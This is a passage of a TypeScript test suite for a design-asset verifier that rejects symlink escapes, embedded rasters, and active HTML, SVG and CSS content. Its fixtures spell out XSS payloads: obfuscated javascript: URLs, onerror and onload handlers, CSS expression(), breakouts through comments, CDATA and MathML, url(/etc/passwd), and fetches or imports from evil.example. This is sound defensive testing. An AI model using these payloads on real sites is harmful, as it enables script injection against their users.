| Folder | Design name | Screenshot | Assets |
|---|---|---|---|
| \`Screen1\` | One | screenshot.png | assets: 1 shared, 0 local |
<!-- design-screens:1230:end -->
`);
      const res = verifyBatchStatic(root);
      expect(res.globalErrors.join('\n')).toContain('DESIGN_INDEX.md screen count mismatch: expected 1');
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rejects shared SVGs that retain embedded raster images', () => {
    const cases = [
      {
        svg: '<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"><image id="i" width="1" height="1" href="data:image/png;base64,AAAA"/></svg>',
        expected: '<image>',
      },
      {
        svg: '<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"><feImage href="data:im&#9;age/png;base64,AAAA"/></svg>',
        expected: '<feImage>',
      },
      {
        svg: '<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"><style>.x { background: url(data:image/png;base64,AAAA); }</style x></svg>',
        expected: 'data:image',
      },
    ];
    for (const { svg: embeddedText, expected } of cases) {
      const embedded = Buffer.from(embeddedText);
      const hash = createHash('sha1').update(embedded).digest('hex').slice(0, 12);
      const name = `${hash}.svg`;
      const root = buildBatch({
        'Screen1/index.html': `<!DOCTYPE html><html><body><img src="../_shared/assets/${name}"></body></html>`,
        'Screen1/arkUIDSL.json': '{}',
        'Screen1/screenshot.png': verifyPng(10, 10),
        [`_shared/assets/${name}`]: embedded,
      }, { dirs: ['_shared/assets'] });
      try {
        const res = verifyBatchStatic(root);
        expect(res.results.get('Screen1')!.errors.join('\n')).toMatch(/disallowed data URL|raster reference in SVG-only batch/);
        expect(res.globalErrors.join('\n')).toContain('embedded raster in shared asset');
        expect(findEmbeddedRasterSvg(embeddedText)).toBe(expected);
      } finally {
        rmSync(root, { recursive: true, force: true });
      }
    }
  });

  it('renames vectorized shared SVGs and rewrites HTML and JSON references', async () => {
    const tile = await sharp({
      create: { width: 2, height: 2, channels: 4, background: { r: 20, g: 200, b: 40, alpha: 1 } },
    }).png().toBuffer();
    const embeddedText = `<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4" viewBox="0 0 4 4"><image id="tile" width="4" height="4" href="data:image/png;base64,${tile.toString('base64')}"/></svg>`;
    const embedded = Buffer.from(embeddedText);
    const oldName = sharedAssetName(embedded, 'svg');
    const root = buildBatch({
      [`_shared/assets/${oldName}`]: embedded,
      'Screen1/index.html': `<!DOCTYPE html><html><body><img src="../_shared/assets/${oldName}"><div style="background:url(../_shared/assets/${oldName})"></div></body></html>`,
      'Screen1/arkUIDSL.json': JSON.stringify({ src: `../_shared/assets/${oldName}` }),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = await vectorizeSharedAssets(root);
      const assetsDir = join(root, '_shared/assets');
      const svgs = readdirSync(assetsDir).filter((name) => name.endsWith('.svg'));
      expect(svgs).toHaveLength(1);
      const newName = svgs[0];
      expect(newName).not.toBe(oldName);
      const newBytes = readFileSync(join(assetsDir, newName));
      expect(newName).toBe(sharedAssetName(newBytes, 'svg'));
      expect(findEmbeddedRasterSvg(newBytes.toString('utf8'))).toBeNull();
      expect(newBytes.toString('utf8')).not.toMatch(/data:image|<image\b/i);
      expect(existsSync(join(assetsDir, oldName))).toBe(false);
      const html = readFileSync(join(root, 'Screen1/index.html'), 'utf8');
      expect(html).toContain(`../_shared/assets/${newName}`);
      expect(html).not.toContain(oldName);
      const json = readFileSync(join(root, 'Screen1/arkUIDSL.json'), 'utf8');
      expect(json).toContain(`../_shared/assets/${newName}`);
      expect(json).not.toContain(oldName);
      expect(res).toEqual({ vectorized: 1, renamed: 1, rewritten: 2 });
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects unsupported embedded rasters in shared SVG asset rewriting', async () => {
    const badSvg = '<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4"><image id="tile" width="4" height="4" href="data:image/png;base64,bm90YXBuZw=="/></svg>';
    const badName = sharedAssetName(Buffer.from(badSvg), 'svg');
    const root = buildBatch({
      [`_shared/assets/${badName}`]: badSvg,
    }, { dirs: ['_shared/assets'] });
    try {
      await expect(vectorizeSharedAssets(root)).rejects.toThrow(/unsupported embedded raster in shared SVG asset/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects shared asset hash collisions after vectorization', async () => {
    const tile = await sharp({
      create: { width: 2, height: 2, channels: 4, background: { r: 20, g: 200, b: 40, alpha: 1 } },
    }).png().toBuffer();
    const embeddedText = `<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4" viewBox="0 0 4 4"><image id="tile" width="4" height="4" href="data:image/png;base64,${tile.toString('base64')}"/></svg>`;
    const embedded = Buffer.from(embeddedText);
    const oldName = sharedAssetName(embedded, 'svg');
    const vectorized = await vectorizeEmbeddedRasterImages(embeddedText);
    expect(vectorized).not.toBeNull();
    const newName = sharedAssetName(Buffer.from(vectorized!.svg), 'svg');
    expect(newName).not.toBe(oldName);
    const root = buildBatch({
      [`_shared/assets/${oldName}`]: embedded,
      [`_shared/assets/${newName}`]: 'different existing asset bytes',
    }, { dirs: ['_shared/assets'] });
    try {
      await expect(vectorizeSharedAssets(root)).rejects.toThrow(/shared asset hash collision after vectorization/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('keeps generated 1230 shared SVG assets free of embedded rasters', () => {
    const root = resolve(process.cwd(), 'docs/ui/source/1230');
    const screenDirs = readdirSync(root, { withFileTypes: true })
      .filter((entry) => entry.isDirectory() && entry.name !== '_shared')
      .map((entry) => entry.name);
    expect(screenDirs).toHaveLength(34);
    const dir = join(root, '_shared/assets');
    expect(readdirSync(dir).filter((name) => name.toLowerCase().endsWith('.svg')).length)
      .toBeGreaterThan(0);
    const offenders = readdirSync(dir)
      .filter((name) => name.toLowerCase().endsWith('.svg'))
      .filter((name) => findEmbeddedRasterSvg(readFileSync(join(dir, name), 'utf8')));
    expect(offenders).toEqual([]);
  }, 20_000);

  it('rejects referenced assets that resolve through symlinks outside the batch', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-verify-symlink-'));
    try {
      const outside = join(work, 'outside.svg');
      writeFileSync(outside, '<svg xmlns="http://www.w3.org/2000/svg"></svg>');
      const root = join(work, 'batch');
      mkdirSync(join(root, 'Screen1'), { recursive: true });
      mkdirSync(join(root, '_shared/assets'), { recursive: true });
      writeFileSync(join(root, 'Screen1/index.html'),
        '<!DOCTYPE html><html><body><img src="../_shared/assets/link.svg"></body></html>');
      writeFileSync(join(root, 'Screen1/arkUIDSL.json'), '{}');
      writeFileSync(join(root, 'Screen1/screenshot.png'), verifyPng(10, 10));
      symlinkSync(outside, join(root, '_shared/assets/link.svg'));
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.errors.join('\n')).toMatch(/symlink/);
      expect(r.missing).toBe(1);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rejects symlinked _shared directories during shared-asset checks', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-verify-shared-symlink-'));
    try {
      const outside = join(work, 'outside');
      mkdirSync(join(outside, 'assets'), { recursive: true });
      const payload = Buffer.from('outside shared svg');
      const hash = createHash('sha1').update(payload).digest('hex').slice(0, 12);
      writeFileSync(join(outside, 'assets', `${hash}.svg`), payload);
      const files = {
        'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
        'Screen1/arkUIDSL.json': '{}',
        'Screen1/screenshot.png': verifyPng(10, 10),
      };
      const symlinkShared = buildBatch(files, { symlinks: { '_shared': outside } });
      const symlinkAssets = buildBatch(files, {
        dirs: ['_shared'],
        symlinks: { '_shared/assets': join(outside, 'assets') },
      });
      try {
        expect(verifyBatchStatic(symlinkShared).globalErrors.join('\n')).toMatch(/symlink/);
        expect(verifyBatchStatic(symlinkAssets).globalErrors.join('\n')).toMatch(/symlink/);
      } finally {
        rmSync(symlinkShared, { recursive: true, force: true });
        rmSync(symlinkAssets, { recursive: true, force: true });
      }
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('parses data-URI srcset entries without phantom local references', () => {
    const refs = extractHtmlRefs(
      '<img srcset="data:image/png;base64,AAAA 1x, ../_shared/assets/b.png 2x">',
    );
    expect(refs.map((r) => r.ref)).toEqual(['data:image/png;base64,AAAA', '../_shared/assets/b.png']);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><img srcset="data:image/png;base64,AAAA 1x"></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.missing).toBe(1);
      expect(r.errors.join('\n')).toContain('disallowed data URL: data:image/png;base64,AAAA');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('decodes entity commas in srcset before extracting every candidate', () => {
    const refs = extractHtmlRefs(
      '<img srcset="../_shared/assets/a.svg 1x&#44; ../_shared/assets/missing.svg 2x">',
    );
    expect(refs.map((r) => r.ref)).toEqual(['../_shared/assets/a.svg', '../_shared/assets/missing.svg']);
    const activeRefs = extractHtmlRefs(
      '<img srcset="../_shared/assets/a.svg 1x&#44; javascript:alert(1) 2x">',
    );
    expect(activeRefs.map((r) => r.ref)).toContain('javascript:alert(1)');
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><img srcset="../_shared/assets/a.svg 1x&#44; ../_shared/assets/missing.svg 2x"></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/assets/a.svg': svg(1, 1),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.missing).toBe(1);
      expect(r.errors.join('\n')).toContain('missing.svg');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects active content in referenced HTML/CSS and shared HTML assets', () => {
    const badHtml = '<!DOCTYPE html><html><body><script>alert(1)</script><div onclick="alert(2)"></div></body></html>';
    const badCss = '.x{width:expression(alert(1));background:url(/etc/passwd)} @import "https://evil.example/x.css";';
    const sharedHtml = '<!DOCTYPE html><html><body><script>alert(3)</script></body></html>';
    const hashHtml = createHash('sha1').update(badHtml).digest('hex').slice(0, 12);
    const hashCss = createHash('sha1').update(badCss).digest('hex').slice(0, 12);
    const hashShared = createHash('sha1').update(sharedHtml).digest('hex').slice(0, 12);
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><body>
<a href="../_shared/assets/${hashHtml}.html">doc</a>
<link rel="stylesheet" href="../_shared/assets/${hashCss}.css">
</body></html>`,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      [`_shared/assets/${hashHtml}.html`]: badHtml,
      [`_shared/assets/${hashCss}.css`]: badCss,
      [`_shared/assets/${hashShared}.html`]: sharedHtml,
    });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toMatch(/active content in referenced asset/);
      expect(errors).toMatch(/CSS expression\(\)/);
      expect(errors).toMatch(/disallowed URL in CSS/);
      expect(res.globalErrors.join('\n')).toMatch(/active content in shared asset/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('detects single-label and userinfo protocol-relative URLs without flagging line comments', () => {
    expect(findExternalUrls('<img src="//intranet/a.png">')).toEqual(['//intranet/a.png']);
    expect(findExternalUrls('//intranet')).toEqual(['//intranet']);
    expect(findExternalUrls('url(//intranet)')).toEqual(['//intranet']);
    expect(findExternalUrls('<img src="//user@cdn.example/x">')).toEqual(['//user@cdn.example/x']);
    expect(findExternalUrls('<img src="//user@intranet">')).toEqual(['//user@intranet']);
    expect(findExternalUrls('const u = "//cdn.example/a.png";')).toEqual(['//cdn.example/a.png']);
    expect(findExternalUrls('var x=1; // single-label host comment\nfoo();')).toEqual([]);
    expect(findExternalUrls('var x=1;//comment\nfoo();')).toEqual([]);
    expect(findExternalUrls('// just a comment\nfoo();')).toEqual([]);
    expect(findExternalUrls('// intranet is a comment\nfoo();')).toEqual([]);
  });

  it('rejects active inline scripts, event handlers, and javascript: URLs', () => {
    const html = `<script>alert(1)</script>
<img src="../_shared/assets/a.png" onerror="alert(2)">
<a href="javascript:alert(3)">x</a>`;
    const active = findActiveHtmlContent(html).join('\n');
    expect(active).toMatch(/inline script content/);
    expect(active).toMatch(/event handler onerror/);
    expect(active).toMatch(/active URL/);
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><body>${html}</body></html>`,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/assets/a.png': verifyPng(1, 1),
    });
    try {
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.errors.join('\n')).toMatch(/active content/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects entity/control-obfuscated active URLs even when a local file matches', () => {
    const active = findActiveHtmlContent(`<a href="java&#x0A;script:alert(1)">a</a>
<a href="java&#09;script:alert(2)">b</a>
<a href="&#1;javascript:alert(3)">c</a>
<a href="java&#13;script:alert(4)">d</a>`).join('\n');
    expect(active).toMatch(/active URL/);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><a href="java&#10;script:alert(1)">x</a></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/assets/placeholder': '',
    });
    try {
      writeFileSync(join(root, 'Screen1', 'java\nscript:alert(1)'), '');
      const res = verifyBatchStatic(root);
      expect(res.results.get('Screen1')!.errors.join('\n')).toMatch(/active URL/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects active containers, meta refresh, CSS schemes, and self-closing scripts', () => {
    const active = findActiveHtmlContent(`<iframe srcdoc="<script>alert(1)</script>"></iframe>
<object data="x"></object>
<embed src="x">
<meta http-equiv="refresh" content="0;url=data:text/html,x">
<div onclick="alert(1)" style="background:url(java&#10;script:alert(2))"></div>
<style>.x{background:url(javascript:alert(3));width:expression(alert(4))}</style>
<script src="../_shared/assets/a.js"/>`).join('\n');
    expect(active).toMatch(/disallowed active element <iframe>/);
    expect(active).toMatch(/disallowed active element <object>/);
    expect(active).toMatch(/disallowed active element <embed>/);
    expect(active).toMatch(/disallowed meta refresh/);
    expect(active).toMatch(/active URL in CSS/);
    expect(active).toMatch(/CSS expression\(\)/);
    expect(active).toMatch(/unexpected script src/);
  });

  it('rejects self-closing style SVG payloads and foreign-content style markup', () => {
    const selfClosing = findActiveHtmlContent('<svg><style/><script>alert(1)</script></style></svg>').join('\n');
    expect(selfClosing).toMatch(/inline script content/);
    const foreign = findActiveHtmlContent('<svg><style><img src=x onerror=alert(1)></style></svg>').join('\n');
    expect(foreign).toMatch(/disallowed <img> with event handler inside SVG <style>/);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><svg><style/><script>alert(1)</script></style></svg></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/assets/placeholder': '',
    });
    try {
      const res = verifyBatchStatic(root);
      expect(res.results.get('Screen1')!.errors.join('\n')).toMatch(/inline script|mismatched/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('treats self-closing HTML style as raw text and rejects MathML style breakout', () => {
    expect(checkHtmlWellFormed('<style/>.x{}</style>')).toBeNull();
    const active = findActiveHtmlContent(
      '<style/>.x{background:url(javascript:alert(1))}</style><script>alert(2)</script>',
    ).join('\n');
    expect(active).toMatch(/active URL in CSS/);
    expect(active).toMatch(/inline script content/);
    const refs = extractHtmlRefs(
      '<style/>.x{background:url("assets/a(1).png")}</style><img src="assets/b.png">',
    );
    expect(refs.map((r) => r.ref)).toEqual(['assets/a(1).png', 'assets/b.png']);
    const math = `<math><style><img src="data:image/png;base64,iVBORw0KGgo=" onerror="document.title='pwn'"></style></math>`;
    expect(findActiveHtmlContent(math).join('\n'))
      .toMatch(/disallowed <img> with event handler inside MathML <style>/);
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><body>${math}</body></html>`,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      expect(res.results.get('Screen1')!.errors.join('\n')).toMatch(/inside MathML <style>/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('treats <![CDATA[ in HTML namespace as a bogus comment ending at the first >', () => {
    const html = '<!DOCTYPE html><html><body><![CDATA[x><script>alert(1)</script><style>.x{background:url(javascript:alert(2))}</style></body></html>';
    expect(checkHtmlWellFormed(html)).toBeNull();
    expect(extractHtmlRefs('<![CDATA[x><img src="../_shared/assets/a.png">').map((r) => r.ref))
      .toEqual(['../_shared/assets/a.png']);
    const active = findActiveHtmlContent(html).join('\n');
    expect(active).toMatch(/inline script content/);
    expect(active).toMatch(/active URL in CSS/);
    const foreign = '<svg><![CDATA[<script>alert(3)</script>]]></svg>';
    expect(findActiveHtmlContent(foreign)).toEqual([]);
    expect(extractHtmlRefs('<svg><![CDATA[<img src="../_shared/assets/a.png">]]></svg>')).toEqual([]);
    const root = buildBatch({
      'Screen1/index.html': html,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toMatch(/inline script content/);
      expect(errors).toMatch(/active URL in CSS/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('treats SVG font breakout attributes as HTML namespace before CDATA scanning', () => {
    for (const attr of ['face="x"', 'color="red"', 'size="4"']) {
      const active = findActiveHtmlContent(
        `<svg><font ${attr}><![CDATA[x><script>alert(1)</script>]]></font></svg>`,
      ).join('\n');
      expect(active).toMatch(/inline script content/);
    }
    const cssActive = findActiveHtmlContent(
      '<svg><font face="x"><![CDATA[x><style>.x{background:url(javascript:alert(1))}</style>]]></font></svg>',
    ).join('\n');
    expect(cssActive).toMatch(/active URL in CSS/);
  });

  it('rejects active content in referenced SVG assets and raw style end-tag variants', () => {
    const badSvg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><rect onload="alert(2)"/></svg>';
    const hash = createHash('sha1').update(badSvg).digest('hex').slice(0, 12);
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><head><style>a{}</style/></head><body>
<img src="../_shared/assets/${hash}.svg"></body></html>`,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      [`_shared/assets/${hash}.svg`]: badSvg,
    });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toMatch(/active content in referenced asset/);
      const active = findActiveHtmlContent('<style>a{}</style/><script>alert(1)</script>').join('\n');
      expect(active).toMatch(/inline script content/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects symlinked required screen files', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-verify-primary-symlink-'));
    try {
      const outside = join(work, 'outside');
      mkdirSync(outside, { recursive: true });
      writeFileSync(join(outside, 'index.html'), '<!DOCTYPE html><html><body></body></html>');
      writeFileSync(join(outside, 'arkUIDSL.json'), '{}');
      writeFileSync(join(outside, 'screenshot.png'), verifyPng(10, 10));
      const root = join(work, 'batch');
      mkdirSync(join(root, 'Screen1'), { recursive: true });
      mkdirSync(join(root, '_shared/assets'), { recursive: true });
      for (const name of ['index.html', 'arkUIDSL.json', 'screenshot.png']) {
        symlinkSync(join(outside, name), join(root, 'Screen1', name));
      }
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.errors.join('\n')).toMatch(/symlink/);
      expect(r.errors.length).toBeGreaterThanOrEqual(3);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('detects active content after HTML5 comment end forms', () => {
    for (const html of [
      '<!--><script>alert(1)</script> -->',
      '<!--x--!><script>alert(3)</script>',
      '<!---><script>alert(2)</script>',
    ]) {
      const active = findActiveHtmlContent(html).join('\n');
      expect(active.length).toBeGreaterThan(0);
    }
    const refs = extractHtmlRefs('<!--><img src="../_shared/assets/a.png">');
    expect(refs.map((r) => r.ref)).toEqual(['../_shared/assets/a.png']);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><!--><script>alert(1)</script> --></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/assets/placeholder': '',
    });
    try {
      const res = verifyBatchStatic(root);
      expect(res.results.get('Screen1')!.errors.join('\n')).toMatch(/inline script content/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects namespace-prefixed scripts in referenced SVG assets', () => {
    const badSvg = '<svg xmlns="http://www.w3.org/2000/svg"><s:script xmlns:s="http://www.w3.org/2000/svg">alert(1)</s:script></svg>';
    const hash = createHash('sha1').update(badSvg).digest('hex').slice(0, 12);
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><body><img src="../_shared/assets/${hash}.svg"></body></html>`,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      [`_shared/assets/${hash}.svg`]: badSvg,
    });
    try {
      const res = verifyBatchStatic(root);
      expect(res.results.get('Screen1')!.errors.join('\n')).toMatch(/script element/);
      const active = findActiveHtmlContent('<svg><s:script>alert(1)</s:script></svg>').join('\n');
      expect(active).toMatch(/inline script content/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('scans referenced JavaScript assets and rejects non-pinned tailwind content', () => {
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><head><script src="../_shared/tailwind-play.js"></script></head><body></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/tailwind-play.js': 'fetch("https://evil.example/x.js")',
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.external).toBeGreaterThanOrEqual(1);
      expect(r.errors.join('\n')).toContain('external URL in referenced asset _shared/tailwind-play.js');
      expect(r.errors.join('\n')).toContain('differs from pinned repository copy');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('allows browser file requests only below the batch root', () => {
    const root = '/tmp/opencode/batch';
    const inside = pathToFileURL(join(root, 'Screen1/index.html')).href;
    expect(isAllowedBrowserFileUrl(root, inside)).toBe(true);
    expect(isAllowedBrowserFileUrl(root, pathToFileURL('/etc/hostname').href)).toBe(false);
    expect(isAllowedBrowserFileUrl(root, pathToFileURL('/tmp/opencode/batch-other/x').href)).toBe(false);
    expect(isAllowedBrowserFileUrl(root, 'https://cdn.example/x.png')).toBe(false);
  });

  it('rejects browser file URLs that traverse symlinks outside the batch root', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-browser-route-'));
    try {
      const outside = join(work, 'outside-secret.txt');
      writeFileSync(outside, 'secret');
      const root = join(work, 'batch');
      mkdirSync(join(root, 'Screen1'), { recursive: true });
      writeFileSync(join(root, 'Screen1/index.html'), 'ok');
      symlinkSync(outside, join(root, 'Screen1/secret.txt'));
      symlinkSync(work, join(root, 'Screen1/dir-link'));
      const allowed = pathToFileURL(join(root, 'Screen1/index.html')).href;
      const symlinkFile = pathToFileURL(join(root, 'Screen1/secret.txt')).href;
      const symlinkDir = pathToFileURL(join(root, 'Screen1/dir-link/outside-secret.txt')).href;
      expect(isAllowedBrowserFileUrl(root, allowed)).toBe(true);
      expect(isAllowedBrowserFileUrl(root, symlinkFile)).toBe(false);
      expect(isAllowedBrowserFileUrl(root, symlinkDir)).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rejects active URLs in arbitrary JSON values and sanitized HTML srcset', () => {
    const cleaned = cleanJsonExternalUrls({
      label: 'javascript:alert(1)',
      meta: 'data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;',
      svg: 'data:image/svg+xml,&lt;svg onload=alert(1)&gt;',
      safe: 'data:image/png;base64,iVBORw0KGgo=',
    }, () => null);
    expect(cleaned.value.label).toBeUndefined();
    expect(cleaned.value.meta).toBeUndefined();
    expect(cleaned.value.svg).toBeUndefined();
    expect(cleaned.value.safe).toBe('data:image/png;base64,iVBORw0KGgo=');
    expect(cleaned.changes.filter((c: { action: string }) => c.action === 'dropped')).toHaveLength(3);

    const html = '<img srcset="../_shared/assets/a.png 1x, javascript:alert(1) 2x"><a href="data:image/svg+xml,%3Csvg%3Eonload%3Dalert(1)%3C/svg%3E">x</a>';
    expect(findActiveHtmlContent(html).join('\n')).toMatch(/active URL in <img srcset>/);
    expect(findActiveHtmlContent(html).join('\n')).toMatch(/active URL in <a href>/);
    const out = applyHtmlFixes('<!DOCTYPE html><html><body><img srcset="assets/a.png 1x, javascript:alert(1) 2x"></body></html>', {
      fonts: new Map(),
      missingFonts: new Set(),
      sharedFonts: new Map(),
    });
    expect(out).not.toContain('javascript:');
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><img src="../_shared/assets/a.png" srcset="../_shared/assets/a.png 1x, javascript:alert(1) 2x"></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        label: 'javascript:alert(1)',
        meta: 'data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;',
        svg: 'data:image/svg+xml,&lt;svg onload=alert(1)&gt;',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/assets/a.png': verifyPng(1, 1),
    });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toMatch(/active URL in <img srcset>/);
      expect(errors).toMatch(/active URL in arkUIDSL\.json/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('recursively validates nested CSS/HTML asset refs and scans nested text assets', () => {
    const badCss = '@import "nested/b.css"; .x{background:url(assets/a.svg)}';
    const nestedCss = '.y{width:expression(alert(1));background:url(/etc/passwd)}';
    const badHtml = '<!DOCTYPE html><html><body><img srcset="assets/a.svg 1x, javascript:alert(1) 2x"><img src="assets/a.svg"></body></html>';
    const badSvg = '<svg xmlns="http://www.w3.org/2000/svg"><image href="assets/inner.svg"/></svg>';
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><head>
<link rel="stylesheet" href="../_shared/assets/a.css">
</head><body><a href="../_shared/assets/b.html">doc</a><img src="../_shared/assets/c.svg"></body></html>`,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      'Screen1/assets/a.svg': svg(1, 1),
      '_shared/assets/a.css': badCss,
      '_shared/assets/nested/b.css': nestedCss,
      '_shared/assets/b.html': badHtml,
      '_shared/assets/c.svg': badSvg,
    });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toMatch(/nested _shared\/assets\/a\.css url missing file: assets\/a\.svg/);
      expect(errors).toMatch(/nested _shared\/assets\/c\.svg image href missing file: assets\/inner\.svg/);
      expect(errors).toMatch(/CSS expression\(\)/);
      expect(errors).toMatch(/disallowed URL in CSS/);
      expect(errors).toMatch(/active URL in <img srcset>/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects cyclic nested CSS imports without hanging or double-scanning', () => {
    const cssA = '@import "b.css";';
    const cssB = '@import "a.css"; .x{width:expression(alert(1))}';
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><head><link rel="stylesheet" href="../_shared/assets/a.css"></head><body></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/assets/a.css': cssA,
      '_shared/assets/b.css': cssB,
    });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toMatch(/CSS expression\(\)/);
      expect(res.results.get('Screen1')!.missing).toBe(0);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('sanitizes decoded CSS escapes and comment-obfuscated @import rules in style blocks and SVG', () => {
    const out = applyHtmlFixes(`<!DOCTYPE html><html><head><style>
.x{background:u\\72l(javascript:alert(1));width:\\65 xpression(alert(2))}
@import/**/"data:text/css,https://evil.example/a.css";
</style></head><body></body></html>`, { fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map() });
    expect(out).not.toMatch(/javascript:|expression\s*\(|data:text\/css|evil\.example/i);
    expect(findActiveHtmlContent(out)).toEqual([]);
    const svgOut = neutralizeSvgExternalUrls(`<svg xmlns="http://www.w3.org/2000/svg">
<style>.x{width:\\65 xpression(alert(1))}</style></svg>`);
    expect(svgOut).not.toMatch(/expression\s*\(/i);
    expect(findActiveHtmlContent(svgOut)).toEqual([]);
  });

  it('neutralizes CSS backslash-newline continuations in HTML, attributes, and SVG styles', () => {
    for (const nl of ['\n', '\r\n']) {
      const splitUrl = `u\\${nl}rl(ht\\${nl}tps:/\\${nl}/evil.example/x.png)`;
      const splitImport = `@\\${nl}import "ht\\${nl}tps://evil.example/y.css"; @\\${nl}import u\\${nl}rl(ht\\${nl}tps:/\\${nl}/evil.example/z.css);`;
      expect(findExternalUrls(splitUrl)).toEqual(['https://evil.example/x.png']);
      expect(normalizeCssForScan(`.x{background:${splitUrl}}`)).toContain('url(https://evil.example/x.png)');
      expect(extractCssUrls(`.x{background:${splitUrl}}`)).toEqual(['https://evil.example/x.png']);
